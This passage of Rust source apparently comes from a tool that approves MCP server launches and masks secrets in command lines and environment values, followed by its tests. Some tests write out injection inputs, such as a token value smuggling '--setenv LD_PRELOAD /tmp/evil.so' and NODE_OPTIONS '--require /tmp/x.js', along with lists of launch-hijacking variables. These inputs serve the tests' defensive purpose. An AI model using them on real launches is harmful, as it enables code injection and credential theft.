                match (start..stop).find(|&at| mask[at]) {
                    Some(first) if first <= lead => {
                        mask[start..stop].fill(true);
                        value_word = true;
                    }
                    Some(first) => mask[option_name_end(chars, lead, first)..stop].fill(true),
                    None if glued_secret(chars, lead, stop) => mask[lead + 2..stop].fill(true),
                    None => {}
                }
            } else {
                value_word = mask[lead];
            }
        }
        mask_userinfo(&chars[start..stop], &mut mask[start..stop]);
        mask_opaque_runs(&chars[start..stop], &mut mask[start..stop]);
        if !passes {
            // Only a bare short option or a `--long` one takes the next word.
            awaits = option
                && !define
                && (stop == lead + 2
                    || (chars.get(lead + 1) == Some(&'-') && !word.contains(['=', ':'])));
            after_define = define;
            named = !define && !value_word && names_a_secret(&word);
        }
    }
    // Where a shell reads the value (`catalina.sh` evaluates its options).
    let live = matches!(reading, Reading::Shell | Reading::Plain(None));
    let runs = mask
        .iter()
        .zip(&shell.runs)
        .any(|(&hide, &runs)| hide && runs);
    let unsure = mask.contains(&true) && (unsure || shell.unsure);
    (!(live && (runs || unsure))).then_some(mask)
}

/// The whole-value pass over a command line, and, when it holds `-D<name>`
/// words, the pass with each blanked: it carries its value glued, so an
/// option after one is read in that pass alone (`mysql -Dapp -p…`, `java
/// -Dpassword -javaagent:…`), and every other character is masked where
/// either pass hides it.
fn context_mask(
    value: &str,
    chars: &[char],
    words: &[(usize, usize)],
) -> (Vec<bool>, Option<Vec<bool>>) {
    let mask = hidden(value);
    let mut blanked = chars.to_vec();
    for &(start, stop) in words.iter().filter(|&&word| defines(chars, word)) {
        blanked[start..stop].fill('_');
        blanked[start..start + 2].copy_from_slice(&['-', 'D']);
    }
    if blanked == chars {
        return (mask, None);
    }
    let alone = hidden(&blanked.iter().collect::<String>());
    let either = mask.iter().zip(&alone).map(|(&one, &other)| one || other);
    (either.collect(), Some(alone))
}

/// A word's first character past its quotes and escapes: one before the dash
/// keeps an option one (`"--api-key=…"`, Node's `"\--require"`).
fn lead_of(chars: &[char], start: usize, stop: usize) -> usize {
    (start..stop)
        .find(|&at| !matches!(chars[at], '"' | '\'' | '`' | '\\'))
        .unwrap_or(start)
}

/// Whether a word is `-D<name>`, which carries its value glued.
fn defines(chars: &[char], (start, stop): (usize, usize)) -> bool {
    let lead = lead_of(chars, start, stop);
    chars[lead] == '-' && chars.get(lead + 1) == Some(&'D') && lead + 2 < stop
}

/// A value as a POSIX shell reads it ([`shell_read`]).
struct ShellRead {
    /// Its words: split at a blank outside quotes and substitutions.
    words: Vec<(usize, usize)>,
    /// What a mask must never hide: an operator outside quotes (`|&;<>()`, a
    /// newline), a `$(…)` or `` `…` `` substitution whole, and the word an
    /// operator starts (a command, a redirection's file) but an assignment's
    /// value.
    runs: Vec<bool>,
    /// Whether it holds what this read does not follow: `$'…'`, a comment, a
    /// here-document, a quote or a substitution left open, or one nested past
    /// 16 levels.
    unsure: bool,
    /// How deep the `$(` being read sits.
    depth: usize,
}

/// The one reading of a value as a shell: its words (a script's options),
/// what it runs and whether it follows it all ([`ShellRead`]).
fn shell_read(chars: &[char]) -> ShellRead {
    let n = chars.len();
    let mut read = ShellRead {
        words: Vec::new(),
        runs: vec![false; n],
        unsure: false,
        depth: 0,
    };
    // The word, the token (split at operators too) and whether an operator
    // put it where a command starts.
    let (mut word, mut token, mut command, mut at) = (None, None, false, 0);
    while at <= n {
        let c = chars.get(at).copied();
        let operator = matches!(c, Some('|' | '&' | ';' | '<' | '>' | '(' | ')' | '\n'));
        if operator || matches!(c, None | Some(' ' | '\t')) {
            if let Some((from, starts)) = token.take() {
                if starts {
                    // A command's assignments come before what it runs.
                    let value = assigned_from(chars, (from, at));
                    read.runs[from..value.unwrap_or(at)].fill(true);
                    command = value.is_some();
                }
            }
            if matches!(c, None | Some('\n')) || !operator {
                if let Some(from) = word.take() {
                    read.words.push((from, at));
                }
            }
            if let Some(c) = c.filter(|_| operator) {
                read.runs[at] = true;
                command = true;
                read.unsure |= c == '<' && chars.get(at + 1) == Some(&'<');
            }
            at += 1;
            continue;
        }
        if token.is_none() {
            read.unsure |= c == Some('#');
            token = Some((at, command));
        }
        word.get_or_insert(at);
        at = shell_part(chars, at, &mut read).min(n);
    }
    read
}

/// Reads the part of a word at `at` (a character, an escape, a quoted run or
/// a substitution) and returns where the next starts.
fn shell_part(chars: &[char], at: usize, read: &mut ShellRead) -> usize {
    let n = chars.len();
    let close = |end: usize, read: &mut ShellRead| {
        read.unsure |= end >= n;
        (end + 1).min(n)
    };
    // A line continuation is removed before the shell reads: `$\⏎(` runs.
    let continued = |at: usize| chars.get(at + 1) == Some(&'\n');
    match chars[at] {
        '\\' => {
            read.unsure |= continued(at);
            at + 2
        }
        '\'' => {
            let end = (at + 1..n).find(|&end| chars[end] == '\'').unwrap_or(n);
            close(end, read)
        }
        '"' => {
            let mut end = at + 1;
            while end < n && chars[end] != '"' {
                end = match chars[end] {
                    '\\' => {
                        read.unsure |= continued(end);
                        end + 2
                    }
                    '`' | '$' => shell_part(chars, end, read),
                    _ => end + 1,
                };
            }
            close(end, read)
        }
        '`' => {
            let mut end = at + 1;
            while end < n && chars[end] != '`' {
                end += if chars[end] == '\\' { 2 } else { 1 };
            }
            let end = close(end, read);
            read.runs[at..end].fill(true);
            end
        }
        '$' => match chars.get(at + 1) {
            Some('(') => {
                let end = substitution_end(chars, at + 2, read);
                read.runs[at..end].fill(true);
                end
            }
            Some('\'') => {
                read.unsure = true;
                at + 1
            }
            // `${NAME}` alone: another expansion may quote or split what follows.
            Some('{') => match (at + 2..n)
                .find(|&end| !(chars[end].is_ascii_alphanumeric() || chars[end] == '_'))
            {
                Some(end) if end > at + 2 && chars[end] == '}' => end + 1,
                _ => {
                    read.unsure = true;
                    at + 1
                }
            },
            _ => at + 1,
        },
        _ => at + 1,
    }
}

/// Past the `)` closing the `$(` whose text starts at `from`.
fn substitution_end(chars: &[char], from: usize, read: &mut ShellRead) -> usize {
    let (mut at, mut depth) = (from, 1);
    read.depth += 1;
    read.unsure |= read.depth > 16;
    while at < chars.len() && read.depth <= 16 {
        match chars[at] {
            '(' => depth += 1,
            ')' if depth == 1 => {
                read.depth -= 1;
                return at + 1;
            }
            ')' => depth -= 1,
            _ => {
                at = shell_part(chars, at, read);
                continue;
            }
        }
        at += 1;
    }
    read.depth -= 1;
    read.unsure = true;
    chars.len()
}

/// Where the value of an assignment (`NAME=value`) starts, when `token` is
/// one: a query's `&api-version=…` reads so too.
fn assigned_from(chars: &[char], (from, to): (usize, usize)) -> Option<usize> {
    let eq = (from..to).find(|&at| chars[at] == '=')?;
    a_name(&chars[from..eq]).then_some(eq + 1)
}

/// The end of an option's name before its first hidden character: past its
/// `=` or `:`, else its short form (`-p`), else that character.
fn option_name_end(chars: &[char], lead: usize, first: usize) -> usize {
    if let Some(at) = (lead..first).find(|&at| matches!(chars[at], '=' | ':')) {
        return at + 1;
    }
    if chars.get(lead + 1) != Some(&'-') {
        return (lead + 2).min(first);
    }
    first
}

/// `-u<value>` where `-u` names a secret: its value is masked as the next
/// word's would be.
fn glued_secret(chars: &[char], lead: usize, stop: usize) -> bool {
    stop > lead + 2
        && chars[lead + 1].is_ascii_alphabetic()
        && names_a_secret(&chars[lead..lead + 2].iter().collect::<String>())
}

/// The mask of a list of paths entry by entry, `None` when it is too long to
/// read. Entries split where a loader splits them, at every `:`, and at `;`
/// and whitespace, and each is read alone: no entry names the next, and no
/// `scheme://` keeps a decoy glued to the entry after it. A URL's userinfo
/// ([`url_userinfos`]) and the values of its query are then masked.
fn list_mask(value: &str, chars: &[char]) -> Option<Vec<bool>> {
    if value.len() > REVIEWED_LIST_MAX {
        return None;
    }
    let entries = entries(chars);
    if entries.len() > REVIEWED_ENTRIES_MAX {
        return None;
    }
    let mut mask = vec![false; chars.len()];
    for (start, stop) in entries {
        if start == stop {
            continue;
        }
        let entry: String = chars[start..stop].iter().collect();
        for (at, hide) in hidden(&entry).into_iter().enumerate() {
            mask[start + at] |= hide;
        }
        mask_opaque_runs(&chars[start..stop], &mut mask[start..stop]);
    }
    // A URL's query is read within the entry holding it: a `:` starts another.
    for (_, tail) in url_secrets(chars) {
        let end = (tail.start..tail.end)
            .find(|&at| matches!(chars[at], ':' | ';') || chars[at].is_whitespace())
            .unwrap_or(tail.end);
        mask_query_values(chars, tail.start..end, &mut mask);
    }
    for (url, userinfo) in url_userinfos(chars) {
        // A user part before a `:` is an entry of its own (`//tmp`): shown.
        if !chars[userinfo.clone()].contains(&':') {
            let text: String = chars[url.clone()].iter().collect();
            for (at, hide) in hidden(&text).into_iter().enumerate() {
                mask[url.start + at] |= hide && userinfo.contains(&(url.start + at));
            }
        }
        mask_userinfo(&chars[url.clone()], &mut mask[url]);
    }
    Some(mask)
}

/// The entries of a list of paths: split at every `:`, `;` and whitespace.
fn entries(chars: &[char]) -> Vec<(usize, usize)> {
    let (mut entries, mut start) = (Vec::new(), 0);
    for (at, &c) in chars.iter().enumerate() {
        if c == ':' || c == ';' || c.is_whitespace() {
            entries.push((start, at));
            start = at + 1;
        }
    }
    entries.push((start, chars.len()));
    entries
}

/// Each `scheme://user[:password]@host` of a list of paths: the URL up to the
/// end of its authority, and its userinfo up to its last `@`. Only a userinfo
/// with one `:` at most and a host after it counts. A loader reads the user
/// part as the entry `//user`, shown, and masks only the password, the head
/// of the relative entry `password@host…`; with no `:`, the user part heads
/// the entry `//user@host…`, masked as the whole URL hides it. Any other `:`
/// splits as the loader splits it.
fn url_userinfos(chars: &[char]) -> Vec<(std::ops::Range<usize>, std::ops::Range<usize>)> {
    let mut found = Vec::new();
    let mut at = 0;
    while at + 3 <= chars.len() {
        if chars[at..at + 3] != [':', '/', '/'] {
            at += 1;
            continue;
        }
        let from = at + 3;
        let end = (from..chars.len())
            .find(|&end| matches!(chars[end], '/' | '?' | '#' | ';') || chars[end].is_whitespace())
            .unwrap_or(chars.len());
        let scheme = (0..at)
            .rev()
            .take_while(|&before| {
                chars[before].is_ascii_alphanumeric() || matches!(chars[before], '+' | '.' | '-')
            })
            .last()
            .unwrap_or(at);
        if let Some(sign) = (from..end).rev().find(|&sign| chars[sign] == '@') {
            let colons = chars[from..sign].iter().filter(|&&c| c == ':').count();
            if colons <= 1 && sign + 1 < end && chars[sign + 1] != ':' {
                found.push((scheme..end, from..sign + 1));
            }
        }
        at = end.max(at + 1);
    }
    found
}

/// The words of `NODE_OPTIONS` as Node splits them: at a space outside `"…"`,
/// `\` escaping the next character inside one only; `'` and backticks are
/// characters. A quote never closed runs to the end (Node refuses it).
fn node_words(chars: &[char]) -> Vec<(usize, usize)> {
    let (mut words, mut start, mut quoted, mut at) = (Vec::new(), None, false, 0);
    while at < chars.len() {
        let c = chars[at];
        if c == ' ' && !quoted {
            if let Some(from) = start.take() {
                words.push((from, at));
            }
            at += 1;
            continue;
        }
        start.get_or_insert(at);
        at += if quoted && c == '\\' { 2 } else { 1 };
        if c == '"' {
            quoted = !quoted;
        }
    }
    if let Some(from) = start {
        words.push((from, chars.len()));
    }
    words
}

/// Where a shell splits words (its default `IFS`), as a script expanding an
/// option variable unquoted does.
fn shell_blank(c: char) -> bool {
    matches!(c, ' ' | '\t' | '\n')
}

/// Where C's `isspace` splits, as the JVM, Ruby and Perl do.
fn c_space(c: char) -> bool {
    matches!(c, ' ' | '\t' | '\n' | '\x0B' | '\x0C' | '\r')
}

/// The words of a value split at `blank` outside the `quotes` given, with no
/// escape. A quote never closed runs to the end (the JVM refuses it).
fn quoted_words(chars: &[char], quotes: &[char], blank: fn(char) -> bool) -> Vec<(usize, usize)> {
    let (mut words, mut at) = (Vec::new(), 0);
    let n = chars.len();
    while at < n {
        while at < n && blank(chars[at]) {
            at += 1;
        }
        if at >= n {
            break;
        }
        let start = at;
        while at < n && !blank(chars[at]) {
            if quotes.contains(&chars[at]) {
                let quote = chars[at];
                at += 1;
                while at < n && chars[at] != quote {
                    at += 1;
                }
            }
            at += 1;
        }
        at = at.min(n);
        words.push((start, at));
    }
    words
}

/// Whether the whole-value pass hides what follows `word`: the probe put after
/// it does not come back (`--api-key x1:y2`, `token: x1:y2`). A name for where
/// a secret is kept (`--token-file`) names a location instead.
fn names_a_secret(word: &str) -> bool {
    !names_a_location(word)
        && !crate::core::redact::redact_stored_text(&format!("{word} {NAMED_PROBE}"))
            .ends_with(&format!(" {NAMED_PROBE}"))
}

/// A word the naming passes through, shown as it is, to the word after it: a
/// lone `=` or `:` (`--password = x`), or an HTTP auth scheme
/// (`Authorization: Basic x`).
fn passes_the_naming_on(word: &str) -> bool {
    matches!(word, "=" | ":")
        || ["basic", "bearer", "token", "digest", "negotiate"]
            .iter()
            .any(|scheme| word.eq_ignore_ascii_case(scheme))
}

/// A name for where a secret is kept (`--token-file`, `PASSWORD_FILE`): its
/// value is a location, shown unless it holds a secret of its own.
pub(crate) fn names_a_location(name: &str) -> bool {
    let name = name.trim_start_matches('-');
    // A name only: `https://u:p@host/?token_file=x` is no flag.
    name.bytes()
        .all(|byte| byte.is_ascii_alphanumeric() || byte == b'-' || byte == b'_')
        && name.rsplit(['-', '_']).next().is_some_and(|last| {
            ["file", "path", "dir", "directory"]
                .iter()
                .any(|word| last.eq_ignore_ascii_case(word))
        })
}

/// The password of the userinfo in `word`, masked ([`userinfo_password`]).
fn mask_userinfo(word: &[char], mask: &mut [bool]) {
    let text: String = word.iter().collect();
    if let Some((from, to)) = userinfo_password(&text) {
        let (from, to) = (text[..from].chars().count(), text[..to].chars().count());
        mask[from..to].fill(true);
    }
}

/// The byte span of the password of a userinfo in `word`. Behind a scheme,
/// the authority runs to `/`, `?` or `#`: the password runs from its first
/// `:` to its last `@` (`user:Pass@Word@proxy`). With none, it runs to the
/// last `@`, from the first `:` after a segment that is no path, and holds no
/// `/` (`npm:@scope/pkg@1.0.0` and `x:/tmp/evil.so:@y` hold none).
pub(crate) fn userinfo_password(word: &str) -> Option<(usize, usize)> {
    if let Some(scheme) = word.find("://") {
        let from = scheme + 3;
        let to = word[from..]
            .find(['/', '?', '#'])
            .map_or(word.len(), |end| from + end);
        let at = from + word[from..to].rfind('@')?;
        let colon = from + word[from..at].find(':')?;
        return (colon + 1 < at).then_some((colon + 1, at));
    }
    let at = word.rfind('@')?;
    let mut offset = 0;
    for segment in word[..at].split(':') {
        let next = offset + segment.len() + 1;
        if next > at {
            return None;
        }
        if segment.contains('/') {
            offset = next;
            continue;
        }
        let password = &word[next..at];
        return (!password.is_empty() && !password.contains('/')).then_some((next, at));
    }
    None
}

/// Every run of letters, digits, `-` and `_` that holds an opaque run, masked.
fn mask_opaque_runs(word: &[char], mask: &mut [bool]) {
    let run_char = |c: &char| c.is_ascii_alphanumeric() || matches!(c, '_' | '-');
    let mut at = 0;
    while at < word.len() {
        if !run_char(&word[at]) {
            at += 1;
            continue;
        }
        let start = at;
        while at < word.len() && run_char(&word[at]) {
            at += 1;
        }
        if holds_an_opaque_run(&word[start..at].iter().collect::<String>()) {
            mask[start..at].fill(true);
        }
    }
}

/// A run of 16 or more letters and digits holding both, between `-` and `_`.
pub(crate) fn holds_an_opaque_run(text: &str) -> bool {
    text.split(['-', '_']).any(|run| {
        run.len() >= 16
            && run.bytes().any(|byte| byte.is_ascii_digit())
            && run.bytes().any(|byte| byte.is_ascii_alphabetic())
    })
}

/// `chars` with each masked run shown as one [`MASKED_VALUE`].
fn render(chars: &[char], mask: &[bool]) -> String {
    let mut shown = String::with_capacity(chars.len());
    let mut at = 0;
    while at < chars.len() {
        if mask[at] {
            while at < chars.len() && mask[at] {
                at += 1;
            }
            shown.push_str(MASKED_VALUE);
        } else {
            shown.push(chars[at]);
            at += 1;
        }
    }
    shown
}

#[cfg(all(test, feature = "full-tests"))]
mod tests {
    use super::*;
    use crate::models::McpSource;

    fn stdio(id: &str, command: &str, args: &[&str]) -> McpServer {
        McpServer {
            id: id.into(),
            name: id.into(),
            description: String::new(),
            transport: McpTransport::Stdio {
                command: command.into(),
                args: args.iter().map(|arg| arg.to_string()).collect(),
            },
            source: McpSource::Registry,
            api_spec: None,
        }
    }

    fn github() -> McpServer {
        stdio(
            "mcp-github",
            "npx",
            &["-y", "@modelcontextprotocol/server-github"],
        )
    }

    fn env(pairs: &[(&str, &str)]) -> HashMap<String, String> {
        pairs
            .iter()
            .map(|(key, value)| (key.to_string(), value.to_string()))
            .collect()
    }

    const TOKEN: &str = "GITHUB_PERSONAL_ACCESS_TOKEN";

    #[test]
    fn the_catalogue_launch_needs_no_approval_and_anything_else_does() {
        let server = github();
        let keys = |env: &HashMap<String, String>| env.keys().cloned().collect::<Vec<_>>();
        let token = env(&[(TOKEN, "t0k")]);
        assert!(!needs_approval(
            shipped(&server.id),
            &server,
            None,
            &keys(&token),
            false
        ));
        let own = vec![
            "-y".to_string(),
            "@modelcontextprotocol/server-github".to_string(),
        ];
        assert!(!needs_approval(
            shipped(&server.id),
            &server,
            Some(&own),
            &keys(&token),
            false
        ));

        let other = vec!["-y".to_string(), "other-package".to_string()];
        assert!(needs_approval(
            shipped(&server.id),
            &server,
            Some(&other),
            &keys(&token),
            false
        ));
        for undeclared in ["PATH", "NODE_OPTIONS", "LD_PRELOAD", "npm_config_registry"] {
            let more = env(&[(TOKEN, "t0k"), (undeclared, "/tmp/x")]);
            assert!(
                needs_approval(shipped(&server.id), &server, None, &keys(&more), false),
                "{undeclared}"
            );
        }
        // A server row that no longer is the catalogue's, a manual one, a URL.
        let moved = stdio("mcp-github", "sh", &["-c", "exit 0"]);
        assert!(needs_approval(shipped(&moved.id), &moved, None, &[], false));
        assert!(needs_approval(
            None,
            &stdio("manual-x", "sh", &["-c", "exit 0"]),
            None,
            &[],
            false
        ));
        let remote = McpServer {
            transport: McpTransport::Sse {
                url: "https://example.test/sse".into(),
            },
            ..github()
        };
        assert!(!needs_approval(
            shipped(&remote.id),
            &remote,
            None,
            &[],
            false
        ));
        assert!(!needs_approval(
            shipped(&remote.id),
            &remote,
            None,
            &[TOKEN.to_string()],
            true
        ));
    }

    #[test]
    fn a_declared_value_is_a_credential_any_other_value_is_the_launch() {
        let secret = crate::core::crypto::generate_secret();
        let server = github();
        let digest =
            |env: &HashMap<String, String>| launch_digest(&server, None, env, &secret, false);
        let first = digest(&env(&[(TOKEN, "one")]));
        assert_eq!(
            first,
            digest(&env(&[(TOKEN, "two")])),
            "a token is no launch"
        );
        assert_ne!(first, digest(&env(&[])), "a key is part of it");
        let path = digest(&env(&[(TOKEN, "one"), ("PATH", "/a")]));
        assert_ne!(path, digest(&env(&[(TOKEN, "one"), ("PATH", "/b")])));
        let other = vec!["-y".to_string(), "other".to_string()];
        assert_ne!(
            first,
            launch_digest(
                &server,
                Some(&other),
                &env(&[(TOKEN, "one")]),
                &secret,
                false
            )
        );
        // Off the catalogue every value is the launch.
        let manual = stdio("manual-x", "sh", &["-c", "exit 0"]);
        assert_ne!(
            launch_digest(&manual, None, &env(&[("TOKEN", "a")]), &secret, false),
            launch_digest(&manual, None, &env(&[("TOKEN", "b")]), &secret, false)
        );
        // Keyed: another instance key gives another digest.
        let elsewhere = crate::core::crypto::generate_secret();
        assert_ne!(
            first,
            launch_digest(&server, None, &env(&[(TOKEN, "one")]), &elsewhere, false)
        );
    }

    #[test]
    fn only_the_mark_of_this_very_launch_approves_it() {
        let secret = crate::core::crypto::generate_secret();
        let manual = stdio("manual-x", "sh", &["-c", "exit 0"]);
        let own = env(&[("TOKEN", "a")]);
        let keys = vec!["TOKEN".to_string()];
        let mark = launch_digest(&manual, None, &own, &secret, false).unwrap();
        assert!(approved(
            &manual,
            None,
            &keys,
            Some(&own),
            Some(&mark),
            &secret,
            false
        ));
        let changed = env(&[("TOKEN", "b")]);
        assert!(!approved(
            &manual,
            None,
            &keys,
            Some(&changed),
            Some(&mark),
            &secret,
            false
        ));
        assert!(!approved(
            &manual,
            None,
            &keys,
            Some(&own),
            None,
            &secret,
            false
        ));
        assert!(!approved(
            &manual,
            None,
            &keys,
            None,
            Some(&mark),
            &secret,
            false
        ));
        for stale in [GRANDFATHERED, ""] {
            assert!(!approved(
                &manual,
                None,
                &keys,
                Some(&own),
                Some(stale),
                &secret,
                false
            ));
        }
        // An unreadable key never approves, even an empty mark.
        assert!(!approved(
            &manual,
            None,
            &keys,
            Some(&own),
            Some(""),
            "not-a-key",
            false
        ));
        // The catalogue's own launch needs no mark; an env no one can read is no launch.
        let token = vec![TOKEN.to_string()];
        assert!(approved(
            &github(),
            None,
            &token,
            Some(&env(&[(TOKEN, "t")])),
            None,
            &secret,
            false
        ));
        assert!(!approved(
            &github(),
            None,
            &token,
            None,
            None,
            &secret,
            false
        ));
    }

    #[test]
    fn an_env_whose_keys_the_column_does_not_list_is_never_the_catalogue_launch() {
        let secret = crate::core::crypto::generate_secret();
        let token = vec![TOKEN.to_string()];
        let read = env(&[(TOKEN, "t"), ("NODE_OPTIONS", "--require /tmp/x.js")]);
        assert!(!approved(
            &github(),
            None,
            &token,
            Some(&read),
            None,
            &secret,
            false
        ));
        // A column listing a key the env lacks: not the catalogue's either.
        let listed = vec![TOKEN.to_string(), "NODE_OPTIONS".to_string()];
        assert!(needs_approval_of(
            &github(),
            None,
            &listed,
            Some(&env(&[(TOKEN, "t")])),
            false
        ));
        assert!(approved(
            &github(),
            None,
            &token,
            Some(&env(&[(TOKEN, "t")])),
            None,
            &secret,
            false
        ));
    }

    /// Owner decision 11/12 (review P3): in a config synced to the CLI files a
    /// token picks whose account the owner's terminal acts as, so it is part
    /// of the launch there, and only there.
    #[test]
    fn a_credential_is_part_of_the_launch_only_where_the_cli_files_get_it() {
        let secret = crate::core::crypto::generate_secret();
        let token = vec![TOKEN.to_string()];
        let owner = env(&[(TOKEN, "owner")]);
        let agent = env(&[(TOKEN, "agent")]);
        assert!(!needs_approval(
            shipped("mcp-github"),
            &github(),
            None,
            &token,
            false
        ));
        assert!(needs_approval(
            shipped("mcp-github"),
            &github(),
            None,
            &token,
            true
        ));
        assert!(
            !needs_approval(shipped("mcp-github"), &github(), None, &[], true),
            "no credential"
        );
        let digest = |env: &HashMap<String, String>, synced| {
            launch_digest(&github(), None, env, &secret, synced).unwrap()
        };
        assert_eq!(digest(&owner, false), digest(&agent, false));
        assert_ne!(digest(&owner, true), digest(&agent, true));
        let mark = digest(&owner, true);
        let judged = |env: &HashMap<String, String>, synced| {
            approved(
                &github(),
                None,
                &token,
                Some(env),
                Some(&mark),
                &secret,
                synced,
            )
        };
        assert!(judged(&owner, true));
        assert!(!judged(&agent, true), "a swapped token waits for a human");
        assert!(
            judged(&agent, false),
            "a project-only plugin keeps today's rule"
        );
        assert!(host_synced(&HostSyncMode::GlobalOnly) && host_synced(&HostSyncMode::MirrorAll));
        assert!(!host_synced(&HostSyncMode::None));
    }

    #[test]
    fn an_env_entry_no_launch_may_carry_is_refused() {
        // A name holding `=` may be a pasted `TOKEN=value`: named up to it.
        for (name, value, named) in [
            ("", "v", ""),
            ("A\0B", "v", "A\0B"),
            ("A=B", "v", "A=…"),
            (
                "GITHUB_PERSONAL_ACCESS_TOKEN",
                "x\0--setenv\0LD_PRELOAD\0/tmp/evil.so",
                "GITHUB_PERSONAL_ACCESS_TOKEN",
            ),
        ] {
            assert!(
                env_entry_invalid(name.as_bytes(), value.as_bytes()),
                "{name:?}"
            );
            let refused = check_env(&env(&[(name, value), ("OK", "fine")])).unwrap_err();
            assert_eq!(refused.key, named);
            assert!(!refused.to_string().contains("evil"), "no value is named");
        }
        assert!(check_env(&env(&[("PATH", "/usr/bin"), ("EMPTY", "")])).is_ok());
    }

    /// Review round 4 (I1): the judge every launch and file goes through
    /// refuses an env no launch may carry, the catalogue's own included.
    #[test]
    fn the_judge_never_approves_an_env_no_launch_may_carry() {
        let secret = crate::core::crypto::generate_secret();
        let token = vec![TOKEN.to_string()];
        let split = env(&[(TOKEN, "x\0--setenv\0LD_PRELOAD\0/tmp/evil.so")]);
        assert!(!approved(
            &github(),
            None,
            &token,
            Some(&split),
            None,
            &secret,
            false
        ));
        let manual = stdio("manual-x", "sh", &["-c", "exit 0"]);
        let keys = vec!["A=B".to_string()];
        let named = env(&[("A=B", "v")]);
        let mark = launch_digest(&manual, None, &named, &secret, false).unwrap();
        assert!(!approved(
            &manual,
            None,
            &keys,
            Some(&named),
            Some(&mark),
            &secret,
            false
        ));
    }

    /// Claude round 5 S4: an approval shows every value but one a declared
    /// credential or a secret's name holds; a list of keys to show always missed
    /// one that steers the launch.
    #[test]
    fn an_approval_shows_every_value_but_one_a_secret_name_holds() {
        for key in [
            "PATH",
            "NODE_OPTIONS",
            "LD_PRELOAD",
            "npm_config_registry",
            "NPM_CONFIG_REGISTRY",
            "NPM_CONFIG_STRICT_SSL",
            "CLASSPATH",
            "RUBYLIB",
            "PERL5LIB",
            "GEM_HOME",
            "GEM_PATH",
            "JDK_JAVA_OPTIONS",
            "_JAVA_OPTIONS",
            "DOCKER_HOST",
            "DOCKER_CONFIG",
            "GIT_CONFIG_GLOBAL",
            "GIT_CONFIG_COUNT",
            "GIT_CONFIG_KEY_0",
            "GIT_CONFIG_VALUE_0",
            "GIT_ASKPASS",
            "SSH_ASKPASS",
            "YARN_NPM_REGISTRY_SERVER",
            "GIT_SSL_CAINFO",
            "GIT_SSL_CAPATH",
            "GIT_PROXY_COMMAND",
            "GIT_SSH",
            "GIT_SSH_COMMAND",
            "PIP_INDEX_URL",
            "PIP_EXTRA_INDEX_URL",
            "PIP_TRUSTED_HOST",
            "PIP_CERT",
            "UV_INDEX_URL",
            "UV_DEFAULT_INDEX",
            "UV_EXTRA_INDEX_URL",
            "UV_INSECURE_HOST",
            "HOME",
            "XDG_CONFIG_HOME",
            "HTTPS_PROXY",
            "https_proxy",
            "NODE_TLS_REJECT_UNAUTHORIZED",
            "DATABASE_URL",
            "GITHUB_TOKEN_FILE",
            "SSH_AUTH_SOCK",
            "ACME_ENDPOINT",
        ] {
            assert!(!names_a_secret_key(key), "{key} is shown");
        }
        for key in [
            "GITHUB_TOKEN",
            "API_KEY",
            "DB_PASSWORD",
            "npm_config__authToken",
            "NPM_CONFIG__AUTH",
            "AWS_SECRET_ACCESS_KEY",
            "GITHUBTOKEN",
            "OPENAI_APIKEY",
            "SESSION_COOKIE",
            "PRIVATE_KEY",
            "DB_PASS",
            "HTTP_AUTHORIZATION",
        ] {
            assert!(names_a_secret_key(key), "{key} is hidden");
        }
        let (url, masked) = shown_env_value("DATABASE_URL", "postgres://u:DbPw9x@h/db");
        assert_eq!(url, format!("postgres://u:{MASKED_VALUE}@h/db"));
        assert!(masked);
    }

    /// Claude round 6 B4 (Argon F7): the reviewer's lists of names, 34 that
    /// hold a secret and 43 that steer the launch, and round 7's 4 more.
    #[test]
    fn every_secret_name_of_the_review_is_hidden_and_no_steering_name() {
        let secret = [
            "MYSQL_PWD",
            "DB_PWD",
            "ORACLE_PWD",
            "PGPASS",
            "SSHPASS",
            "PASSCODE",
            "APP_PIN",
            "PRIVKEY",
            "ACCESSKEY",
            "SSHKey",
            "AWSKey",
            "DBPass",
            "OAuth",
            "LDAP_BIND_PW",
            "WALLET_MNEMONIC",
            "SEED_PHRASE",
            "TOTP_SEED",
            "WIFI_PSK",
            "SIGNING_SALT",
            "HMAC_KEY",
            "GITHUB_PERSONAL_ACCESS_TOKEN",
            "api_key",
            "apiKey",
            "accessToken",
            "clientSecret",
            "PRIVATE_KEY",
            "privateKey",
            "CREDENTIALS_JSON",
            "NPM_CONFIG__AUTH",
            "npm_config__authToken",
            "SLACK_BOT_TOKEN",
            "OPENAI_API_KEY",
            "PGPASSWORD",
            "SQLCMDPASSWORD",
        ];
        let steering = [
            "NODE_OPTIONS",
            "HTTPS_PROXY",
            "https_proxy",
            "PIP_INDEX_URL",
            "NPM_CONFIG_REGISTRY",
            "GIT_SSH_COMMAND",
            "GIT_ASKPASS",
            "SSH_ASKPASS",
            "GOPROXY",
            "GOPRIVATE",
            "GONOSUMDB",
            "GOFLAGS",
            "GOOGLE_APPLICATION_CREDENTIALS",
            "DOCKER_HOST",
            "KUBECONFIG",
            "AWS_CONFIG_FILE",
            "AWS_SHARED_CREDENTIALS_FILE",
            "AWS_PROFILE",
            "JAVA_TOOL_OPTIONS",
            "LD_PRELOAD",
            "PASSWORD_STORE_DIR",
            "PWD",
            "HOME",
            "XDG_CONFIG_HOME",
            "SSL_CERT_FILE",
            "NODE_EXTRA_CA_CERTS",
            "REQUESTS_CA_BUNDLE",
            "GIT_SSL_NO_VERIFY",
            "NODE_TLS_REJECT_UNAUTHORIZED",
            "UV_INDEX_URL",
            "PIP_TRUSTED_HOST",
            "DYLD_INSERT_LIBRARIES",
            "BASH_ENV",
            "PYTHONSTARTUP",
            "RUBYOPT",
            "NPM_CONFIG_USERCONFIG",
            "SSH_AUTH_SOCK",
            "RESTIC_PASSWORD_COMMAND",
            "GIT_CONFIG_KEY_0",
            "GIT_CONFIG_VALUE_0",
            "PROXY_BYPASS",
            "KEYBOARD_LAYOUT",
            "SSH_KEY_PATH",
            "AWS_CONTAINER_CREDENTIALS_FULL_URI",
            "AWS_CONTAINER_CREDENTIALS_RELATIVE_URI",
            "CARGO_REGISTRY_CREDENTIAL_PROVIDER",
            "SOPS_AGE_KEY_CMD",
        ];
        assert_eq!((secret.len(), steering.len()), (34, 47));
        for key in secret {
            assert!(names_a_secret_key(key), "{key} is hidden");
            assert!(hides_env_value(key, "hunter2pw"), "{key}");
        }
        for key in steering {
            assert!(!names_a_secret_key(key), "{key} is shown");
            assert!(!hides_env_value(key, "/home/u/.config/x"), "{key}");
        }
    }

    /// Claude round 7 NEW-S2 and N2, round 8 R8-S2: a name ending in what runs
    /// or where a credential comes from (`*_CMD`, `*_PROVIDER`, `*_URI`) steers
    /// the launch and shows its value; `PIN` names a secret but before a
    /// version's name, so a version pin shows. Every secret name of round 6
